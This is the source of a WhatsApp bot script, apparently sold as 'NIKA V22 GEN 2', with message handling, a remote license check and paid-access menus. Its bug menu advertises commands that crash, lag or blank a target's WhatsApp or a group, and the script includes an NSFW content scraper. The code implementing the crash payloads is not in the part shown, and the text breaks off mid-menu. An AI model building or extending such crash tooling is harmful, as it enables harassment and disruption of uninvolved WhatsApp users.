/*
#Baca!! 
- Riname Seperlunya Aja Biar Kagak Eror, Kalo Eror Tanggung Sendiri!! 
- Gk Usah Hapus Credits Kalo Mau Hapus Minimal Kasih Credits Di Tqto🤓
- Credits : Depayy ϟ Kelpin
~ No Sell No Send Ke Pt Lu Pake Buat Pribadi Aja Anjeng
~ Terima Kasih
*/

require('./config');
const fs = require('fs');
const axios = require('axios');
const chalk = require("chalk");
const util = require("util");
const moment = require("moment-timezone");
const path = require("path")
const os = require('os')
const vm = require('vm');
const sharp = require('sharp')
const pino = require('pino');
const didyoumean = require('didyoumean');
const similarity = require('similarity');
const figlet = require('figlet');
const gradient = require('gradient-string');
const readline = require("readline");
const logger = pino({ level: 'debug' });
const search = require("yt-search");
const { youtube } = require("btch-downloader");
const { Client } = require('ssh2');
const crypto = require('crypto');
const cheerio = require('cheerio');
const deniedCooldown = new Map();
const COOLDOWN = 5 * 60 * 1000;
const {
    spawn, 
    exec,
    execSync 
   } = require('child_process');
const { makeWASocket, makeCacheableSignalKeyStore, downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, generateWAMessageContent, generateWAMessage, makeInMemoryStore, prepareWAMessageMedia, generateWAMessageFromContent, MediaType, areJidsSameUser, WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, GroupMetadata, initInMemoryKeyStore, getContentType, MiscMessageGenerationOptions, useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, WALocationMessage, ReconnectMode, WAContextInfo, proto, WAGroupMetadata, ProxyAgent, waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, MediaConnInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, WAMediaUpload, mentionedJid, processTime, Browser, MessageType, Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, GroupSettingChange, DisconnectReason, WASocket, getStream, WAProto, isBaileys, PHONENUMBER_MCC, AnyMessageContent, useMultiFileAuthState, fetchLatestBaileysVersion, templateMessage, InteractiveMessage, Header } = require('@otaxayuns/baileys')

module.exports = depayy = async (depayy, m, chatUpdate, store) => {
    try {
        const body = (
            m.mtype === "conversation" ? m.message.conversation :
            m.mtype === "imageMessage" ? m.message.imageMessage.caption :
            m.mtype === "videoMessage" ? m.message.videoMessage.caption :
            m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text :
            m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId :
            m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId :
            m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId :
            m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg.nativeFlowResponseMessage.paramsJson).id :
            m.mtype === "templateButtonReplyMessage" ? m.msg.selectedId :
            m.mtype === "messageContextInfo" ? m.message.buttonsResponseMessage?.selectedButtonId || m.message.listResponseMessage?.singleSelectReply.selectedRowId || m.text : "");
        const content = JSON.stringify(m.message)
        
        const isText = ["extendedTextMessage", "conversation"].includes(m.mtype)
		const isImage = ["imageMessage"].includes(m.mtype)
		const isVideo = ["videoMessage"].includes(m.mtype)
		const isSticker = ["stickerMessage"].includes(m.mtype)
		const isAudio = ["audioMessage"].includes(m.mtype) && !(m.message[m.mtype]?.ptt)
		const isVoice = ["audioMessage"].includes(m.mtype) && !!(m.message[m.mtype]?.ptt)
		const isViewOnce = ["viewOnceMessageV2", "viewOnceMessage"].includes(m.mtype)
		const isContact = ["contactMessage", "contactsArrayMessage"].includes(m.mtype)
		const isLocation = ["locationMessage"].includes(m.mtype)
		const isDocument = ["documentMessage", "documentWithCaptionMessage"].includes(m.mtype)
		const isProtocol = ["protocolMessage"].includes(m.mtype)
		const isPollUpdate = ["pollUpdateMessage"].includes(m.mtype)
		const isPollCreation = ["pollCreationMessage"].includes(m.mtype)
		const isButtonList = ["interactiveResponseMessage"].includes(m.mtype)
		const isButtonReply = ["templateButtonReplyMessage"].includes(m.mtype)
		const isAllMedia = ["imageMessage", "videoMessage", "stickerMessage", "audioMessage", "viewOnceMessageV2", "viewOnceMessage", "contactMessage", "contactsArrayMessage", "locationMessage", "documentMessage", "documentWithCaptionMessage"].includes(m.mtype)
		const isQuotedViewOnce = m.mtype === "extendedTextMessage" && content.includes("viewOnceMessage")
        
        const sender = m.key.fromMe ? depayy.user.id.split(":")[0] + "@s.whatsapp.net" || depayy.user.id
: m.key.participant || m.key.remoteJid;
        
        const senderNumber = sender.split('@')[0];
        const budy = (typeof m.text === 'string' ? m.text : '');
        const prefa = global.prefa
        const prefixRegex = /^[°•π÷×¶∆£¢€¥®™+✓_=|~!?@#$%^&.©^]/;
        const prefix = prefixRegex.test(body) ? body.match(prefixRegex)[0] : ''
        const from = m.key.remoteJid;
        const isGroup = from.endsWith("@g.us");
        const premium = JSON.parse(fs.readFileSync("./database/premium.json"))
        const reseller = JSON.parse(fs.readFileSync("./database/reseller.json"))
        const contacts = JSON.parse(fs.readFileSync("./database/ctcs.json"))
        const unli = JSON.parse(fs.readFileSync("./database/unli.json"))
        const OWNER_PATH = "./database/owner.json"
        const ownerbot = JSON.parse(fs.readFileSync(OWNER_PATH))
        const isOwner = ownerbot.includes(sender)
        const isUnli = unli.includes(m.chat)
        const botNumber = await depayy.decodeJid(depayy.user.id);
        const isPremium = premium.includes(m.sender)
        const isReseller = reseller.includes(m.sender)
        const isCmd = body.startsWith(prefix);
        const command = isCmd ? body.slice(prefix.length).trim().split(' ').shift().toLowerCase() : '';
        const command2 = body.replace(prefix, '').trim().split(/ +/).shift().toLowerCase()
        const args = body.trim().split(/ +/).slice(1);
        const pushname = m.pushName || "No Name";
        const isCreator = [botNumber, ...ownerbot, ...global.owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
        const text = q = args.join(" ");
        const quoted = m.quoted ? m.quoted : m;
        const mime = (quoted.msg || quoted).mimetype || '';
        const qmsg = (quoted.msg || quoted);
        const isMedia = /image|video|sticker|audio/.test(mime);
        const groupMetadata = isGroup ? await depayy.groupMetadata(m.chat).catch((e) => {}) : "";
        const groupOwner = isGroup ? groupMetadata.owner : "";
        const groupName = m.isGroup ? groupMetadata.subject : "";
        const participants = isGroup ? await groupMetadata.participants : "";
        const groupAdmins = isGroup ? await participants.filter((v) => v.admin !== null).map((v) => v.id) : "";
        const groupMembers = isGroup ? groupMetadata.participants : "";
        const isGroupAdmins = isGroup ? groupAdmins.includes(m.sender) : false;
        const isBotGroupAdmins = isGroup ? groupAdmins.includes(botNumber) : false;
        const isBotAdmins = isGroup ? groupAdmins.includes(botNumber) : false;
        const isAdmins = isGroup ? groupAdmins.includes(m.sender) : false;        
        const { smsg, formatp, tanggal, formatDate, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, capital } = require('./library/myfunction');
 
// Foto
const nika = fs.readFileSync('./image/depay.jpg')
const img = fs.readFileSync('./image/kelpin.jpg')
const musik = fs.readFileSync('./image/sawit.mp3')

const {
    imageToWebp, 
    videoToWebp, 
    writeExifImg, 
    writeExifVid, 
    writeExif, 
    addExif 
} = require('./library/exif')      

// Database Maklu
const keamanan = 'https://raw.githubusercontent.com/kelvinzXd-afk/nikav21/refs/heads/main/nikav21.json';
let registeredBotNumbers = [];

async function loadBotDatabase() {
    try {
        const res = await axios.get(keamanan);
        registeredBotNumbers = Array.isArray(res.data.Numbers) ? res.data.Numbers : [];
    } catch (e) {
    }
}

function isBotNumberRegistered(botNumber) {
    const botNum = botNumber.split("@")[0];
    if (!Array.isArray(registeredBotNumbers)) return false;
    return registeredBotNumbers.includes(botNum);
}
if (!registeredBotNumbers.length) {
    await loadBotDatabase();
}

if (!depayy.public && !isCreator) return;

if (m.message) {
    console.log(chalk.cyan.bold(`▢ New Message`));
    console.log(
        chalk.blue(
            `   ⌬ Tanggal: ${new Date().toLocaleString()} \n` +
            `   ⌬ Pesan: ${m.body || m.mtype} \n` +
            `   ⌬ Pengirim: ${pushname} \n` +
            `   ⌬ JID: ${senderNumber}`
        )
    );
    
    if (m.isGroup) {
        console.log(
            chalk.blue(
                `   ⌬ Grup: ${groupName} \n` +
                `   ⌬ GroupJid: ${m.chat}`
            )
        );
    }
    console.log();
}

// Function
function getGreeting(hour) {
  if (hour >= 0 && hour < 5) return "Late Night 🌌";
  else if (hour >= 5 && hour < 10) return "Good Morning 🌅";
  else if (hour >= 10 && hour < 15) return "Good Noon ☀️";
  else if (hour >= 15 && hour < 18) return "Good Afternoon 🌇";
  else if (hour >= 18 && hour < 19) return "Good Evening 🌆";
  else if (hour >= 19 && hour < 23) return "Good Night 🌃";
  else return "Midnight 🌌";
}

const nowJakarta = moment().tz('Asia/Jakarta');
const nowMakassar = moment().tz('Asia/Makassar');
const nowJayapura = moment().tz('Asia/Jayapura');
const hariIni = nowJakarta.format('dddd, DD MMMM YYYY');
const wib = nowJakarta.format('HH:mm:ss');
const wita = nowMakassar.format('HH:mm:ss');
const wit = nowJayapura.format('HH:mm:ss');   
const ucapanJakarta = getGreeting(parseInt(nowJakarta.format('HH')));
const ucapanMakassar = ucapanJakarta;
const ucapanJayapura = ucapanJakarta;

const example = (teks) => {
return `\n *Cara Penggunaan Command :*\n *${prefix+command}* ${teks}\n`
}
  
const qkontak = {
key: {
participant: `0@s.whatsapp.net`,
...(botNumber ? {
remoteJid: `status@broadcast`
} : {})
},
message: {
'contactMessage': {
'displayName': `wisKelpin`,
'vcard': `BEGIN:VCARD\nVERSION:3.0\nN:XL;ttname,;;;\nFN:ttname\nitem1.TEL;waid=62895327469719:62895327469719\nitem1.X-ABLabel:Ponsel\nEND:VCARD`,
sendEphemeral: true
}}
}

const lol = {
  key: {
    fromMe: false,
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast"
  },
  message: {
    liveLocationMessage: {
      degreesLatitude: -6.9175,
      degreesLongitude: 107.6191,
      caption: "𝐰𝐢𝐬𝐊𝐞𝐥𝐩𝐢𝐧\n𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐", 
      sequenceNumber: "1656662991",
      contextInfo: {
        forwardingScore: 999999,
        isForwarded: true
      }
    }
  }
}

// Nika Eai
const depayybut = (anu) => {
const {message, key} = generateWAMessageFromContent(m.chat, {
  interactiveMessage: {
    body: {text: anu},
    footer: {text: `Nika-Ai`},
    nativeFlowMessage: {
      buttons: [{text: "depayy"}
           ],
    }
  },
}, {quoted: { key: { participant: '0@s.whatsapp.net', remoteJid: "0@s.whatsapp.net" }, message: { conversation: `NIKA - AI`}}})
 depayy.relayMessage(m.chat, {viewOnceMessage:{message}}, {messageId:key.id})
}

// Fansen Nsfw
async function randomNsFw() {
			return new Promise((resolve, reject) => {
				const page = Math.floor(Math.random() * 1153)
				axios.get('https://sfmcompile.club/page/' + page).then((data) => {
					const $ = cheerio.load(data.data)
					const hasil = []
					$('#primary > div > div > ul > li > article').each(function (a, b) {
						hasil.push({
							title: $(b).find('header > h2').text(),
							link: $(b).find('header > h2 > a').attr('href'),
							category: $(b).find('header > div.entry-before-title > span > span').text().replace('in ', ''),
							share_count: $(b).find('header > div.entry-after-title > p > span.entry-shares').text(),
							views_count: $(b).find('header > div.entry-after-title > p > span.entry-views').text(),
							type: $(b).find('source').attr('type') || 'image/jpeg',
							video_1: $(b).find('source').attr('src') || $(b).find('img').attr('data-src'),
							video_2: $(b).find('video > a').attr('href') || ''
						})
					})
					resolve(hasil)
				})
			})
		}

// Reply Text
const payreply = async (teks) => {
  let mentionList = []
  let regex = /@?(\d{8,15})/g
  let match

  while ((match = regex.exec(teks)) !== null) {
    let number = match[1]
    let jid = number + "@s.whatsapp.net"
    mentionList.push(jid)
  }
  await depayy.sendMessage(
    m.chat,
    {
      text: teks,
      contextInfo: {
        mentionedJid: mentionList,
        forwardingScore: 999999,
        isForwarded: true,
        forwardedNewsletterMessageInfo: {
          newsletterJid: '120363406007019063@newsletter',
          serverMessageId: 145,
          newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
        },
        externalAdReply: {
          showAdAttribution: false,
          containsAutoReply: true,
          title: 'wisKelpin',
          body: 'NIKA V22 GEN2',
          previewType: 'VIDEO',
          thumbnailUrl: 'https://img2.pixhost.to/images/6288/702761322_depayy.jpg',
          sourceUrl: 'https://whatsapp.com'
        }
      }
    },
    {
      quoted: {
        key: {
          fromMe: false,
          participant: '0@s.whatsapp.net',
          remoteJid: 'status@broadcast'
        },
        message: {
          conversation: '𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐'
        }
      }
    }
  )
}

async function replybug(teks, target) {
    let jid = (target || m.sender).split('@')[0]

    let msg = generateWAMessageFromContent(m.chat, {
        viewOnceMessage: {
            message: {
                messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2
                },
                interactiveMessage: proto.Message.InteractiveMessage.create({
                    contextInfo: {
                        mentionedJid: [m.sender],
                        forwardingScore: 999999,
                        isForwarded: true,
                        forwardedNewsletterMessageInfo: {
                            newsletterJid: "120363406007019063@newsletter",
                            newsletterName: `𝐊𝐄𝐋𝐏𝐈𝐍`,
                            serverMessageId: 145
                        }
                    },
                    body: proto.Message.InteractiveMessage.Body.create({
                        text: teks
                    }),
                    footer: proto.Message.InteractiveMessage.Footer.create({
                        text: `© Kelpin`
                    }),
                    header: proto.Message.InteractiveMessage.Header.create({
                        title: ``,
                        subtitle: "",
                        hasMediaAttachment: true,
                        ...(await prepareWAMessageMedia({ image: { url: `https://img2.pixhost.to/images/6282/702605761_depayy.jpg` } }, { upload: depayy.waUploadToServer })),
                    }),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                        buttons: [
                            {
                                name: "cta_url",
                                buttonParamsJson: `{\"display_text\":\"Buy Script\",\"url\":\"https://wa.me/6283192054753\",\"merchant_url\":\"https://www.google.com\"}`
                            },
                            {
                                name: "cta_url",
                                buttonParamsJson: `{\"display_text\":\"Cek Target\",\"url\":\"https://wa.me/${jid}\",\"merchant_url\":\"https://www.google.com\"}`
                            }
                        ],
                    }),
                })
            }
        }
    }, { quoted: m })

    await depayy.relayMessage(msg.key.remoteJid, msg.message, {
        messageId: msg.key.id
    })
}

// Reply Text Bak Gb
async function replybug2(teks) {
let msg = generateWAMessageFromContent(m.chat, {
viewOnceMessage: {
message: {
"messageContextInfo": {
"deviceListMetadata": {},
"deviceListMetadataVersion": 2
},
interactiveMessage: proto.Message.InteractiveMessage.create({
contextInfo: {
mentionedJid: [m.sender],
forwardingScore: 999999,
isForwarded: true,
forwardedNewsletterMessageInfo: {
newsletterJid: "120363406007019063@newsletter",
newsletterName: `𝐊𝐄𝐋𝐏𝐈𝐍`,
serverMessageId: 145
}
},
body: proto.Message.InteractiveMessage.Body.create({
text: teks
}),
footer: proto.Message.InteractiveMessage.Footer.create({
text: `© Kelpin`
}),
header: proto.Message.InteractiveMessage.Header.create({
  title: ``,
  subtitle: "",
  hasMediaAttachment: true,
  ...(await prepareWAMessageMedia(
    { image: { url: "https://img2.pixhost.to/images/6282/702605761_depayy.jpg" } },
    { upload: depayy.waUploadToServer }
  )),
}),
gifPlayback: true,
nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
buttons: [
{
name: "cta_url",
buttonParamsJson: `{\"display_text\":\"Developer Information\",\"url\":\"https://whatsapp.com/channel/0029VbBC3Qs29758iEaLcf1Y\",\"merchant_url\":\"https://www.google.com\"}`
}],
}), })}
}}, {quoted: lol})
await depayy.relayMessage(msg.key.remoteJid, msg.message, {
messageId: msg.key.id
})
}

// Reply Database
async function replydebe(teks) {
let msg = generateWAMessageFromContent(m.chat, {
viewOnceMessage: {
message: {
"messageContextInfo": {
"deviceListMetadata": {},
"deviceListMetadataVersion": 2
},
interactiveMessage: proto.Message.InteractiveMessage.create({
contextInfo: {
mentionedJid: [m.sender],
forwardingScore: 999999,
isForwarded: true,
forwardedNewsletterMessageInfo: {
newsletterJid: "120363406007019063@newsletter",
newsletterName: `𝐊𝐄𝐋𝐏𝐈𝐍`,
serverMessageId: 145
}
},
body: proto.Message.InteractiveMessage.Body.create({
text: teks
}),
footer: proto.Message.InteractiveMessage.Footer.create({
text: `© Kelpin`
}),
header: proto.Message.InteractiveMessage.Header.create({
  title: ``,
  subtitle: "",
  hasMediaAttachment: true,
  ...(await prepareWAMessageMedia(
    { image: { url: "https://img2.pixhost.to/images/6291/702790052_rqdb9wts80.jpg" } },
    { upload: depayy.waUploadToServer }
  )),
}),
gifPlayback: true,
nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
buttons: [
{
name: "cta_url",
buttonParamsJson: `{\"display_text\":\"Buy Akses\",\"url\":\"https://wa.me/6283192054753\",\"merchant_url\":\"https://www.google.com\"}`
}],
}), })}
}}, {quoted: lol})
await depayy.relayMessage(msg.key.remoteJid, msg.message, {
messageId: msg.key.id
})
}

async function safeReplyDebe(teks) {
    const now = Date.now();
    const last = deniedCooldown.get(m.sender) || 0;
    if (now - last > COOLDOWN) {
        deniedCooldown.set(m.sender, now);
        await replydebe(teks);
    }
}

// Ya Anu Pokoknya
const isBotRegisteredNow = isBotNumberRegistered(botNumber);

if (!isBotRegisteredNow) {
    const teksIlegal = `*⛔ ACCESS DENIED ⛔*

⚠️ *ERROR: UNAUTHORIZED EXECUTION*
Nomor bot ini tidak terdaftar dalam database NIKA V22 GEN 2.

『 𝐃𝐄𝐓𝐀𝐈𝐋 𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 』
⌲ *Number:* ${botNumber.split('@')[0]}
⌲ *Status:* Unregistered ❌
⌲ *Reason:* Illegal Script Access

📌 HOW TO ACTIVATE
- Pastikan nomor bot kamu terdaftar di database resmi Nika.
- Hubungi developer untuk melakukan pendaftaran atau membeli akses resmi.
- Jangan menggunakan cara ilegal, apalagi mencuri lewat panel ya😹.
- Setelah nomor bot terdaftar, restart bot agar perubahan berlaku.
- Gunakan bot sesuai aturan, jangan menyalahgunakan bot apalagi untuk merugikan orang lain yang tidak bersalah.`;

    await safeReplyDebe(teksIlegal);
    return;
}
    
switch (command) {
    case "v22gen2":
    case "menu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐒𝐎𝐒𝐌𝐄𝐃 𝐎𝐖𝐍𝐄𝐑 [夔]\`
TikTok : tiktok.com/@kelppyp
Telegram : t.me/hope6166
`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/6932/711691657_ocle0ychnp.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑩𝒖𝒈 𝑨𝒏𝒅 𝑪𝒓𝒂𝒔𝒉 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".bugmenu" },
                                                { title: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑶𝒘𝒏𝒆𝒓 𝑩𝒐𝒕 𝑪𝒐𝒏𝒕𝒓𝒐𝒍 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".ownermenu" },
                                                { title: "𝐅𝐮𝐧 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑭𝒖𝒏 𝑨𝒏𝒅 𝑬𝒏𝒕𝒆𝒓𝒕𝒂𝒊𝒏𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".funmenu" },
                                                { title: "𝐂𝐩𝐚𝐧𝐞𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑪𝒑𝒂𝒏𝒆𝒍 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".cpanelmenu" },
                                                { title: "𝐍𝐬𝐟𝐰 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝟏𝟖+ 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".nsfwmenu" },
                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: sawit,
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;

case "bugmenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐏𝐑𝐈𝐕𝐀𝐓𝐄 𝐁𝐔𝐆 [夔]\`
→ .nika-crashinvis 628xxx
→ .delaymaker 628xxx
→ .nika-bulldozer 628xxx
→ .blank-nika 628xxx 
→ .nika-ios 628xxx

\`[夔] 𝐁𝐔𝐆 𝐆𝐑𝐎𝐔𝐏 [夔]\`
→ .nika-killgroup *Link Group*
→ .nika-blankgroup *Link Group*
`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/5868/697135286_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑶𝒘𝒏𝒆𝒓 𝑩𝒐𝒕 𝑪𝒐𝒏𝒕𝒓𝒐𝒍 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".ownermenu" },
                                                { title: "𝐅𝐮𝐧 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑭𝒖𝒏 𝑨𝒏𝒅 𝑬𝒏𝒕𝒆𝒓𝒕𝒂𝒊𝒏𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".funmenu" },
                                                { title: "𝐂𝐩𝐚𝐧𝐞𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑪𝒑𝒂𝒏𝒆𝒍 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".cpanelmenu" },
                                                { title: "𝐍𝐬𝐟𝐰 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝟏𝟖+ 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".nsfwmenu" },
